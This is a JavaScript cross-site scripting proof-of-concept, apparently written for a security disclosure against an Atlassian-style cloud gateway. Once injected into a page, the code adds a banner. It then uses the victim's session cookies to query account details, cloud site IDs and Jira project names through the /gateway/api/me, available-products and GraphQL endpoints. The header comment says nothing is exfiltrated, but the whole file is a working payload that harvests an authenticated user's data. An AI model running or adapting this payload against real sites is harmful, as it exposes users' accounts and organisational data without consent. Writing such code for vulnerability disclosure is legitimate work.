// Harmless PoC: marks the page and reads the visitor's OWN data into the page only. Nothing is exfiltrated.
(async function(){
  document.title = 'XSS-TRUSTED on ' + location.host;
  var hdr = document.createElement('div');
  hdr.id = 'xss-trusted-banner';
  hdr.style.cssText='position:fixed;z-index:2147483647;top:0;left:0;right:0;background:#c00;color:#fff;font:14px/1.4 monospace;padding:8px 12px;white-space:pre;max-height:50vh;overflow:auto';
  hdr.textContent = 'XSS-TRUSTED executing on ' + location.host + ' (referrer=' + document.referrer + ')';
  document.documentElement.appendChild(hdr);
  function line(s){ hdr.textContent += '\n' + s; console.log('[xss-trusted] ' + s); }
  try {
    var me = await (await fetch('/gateway/api/me', {credentials:'include'})).json();
    line('same-origin /gateway/api/me name=' + (me && me.name) + ' account_id=' + (me && me.account_id));
  } catch(e) { line('me failed: ' + e.message); }
  try {
    var ap = await (await fetch('/gateway/api/ais/available-products', {credentials:'include'})).json();
    var sites = (ap.sites||[]).map(function(s){return s.cloudId + ' (' + s.displayName + ')';});
    line('available-products sites=' + JSON.stringify(sites));
    if ((ap.sites||[]).length) {
      var cid = ap.sites[0].cloudId;
      var q = 'query XpProj($c:ID!){jira{allJiraProjects(cloudId:$c,first:5,filter:{types:[SOFTWARE,BUSINESS]}){edges{node{key name}}}}}';
      var pr = await (await fetch('/gateway/api/graphql',{method:'POST',credentials:'include',headers:{'content-type':'application/json'},body:JSON.stringify({operationName:'XpProj',query:q,variables:{c:cid}})})).json();
      var projs = (pr.data && pr.data.jira && pr.data.jira.allJiraProjects && pr.data.jira.allJiraProjects.edges || []).map(function(e){return e.node.key + '=' + e.node.name;});
      line('cloudId=' + cid + ' jira projects=' + JSON.stringify(projs));
    }
  } catch(e) { line('listing failed: ' + e.message); }
})();
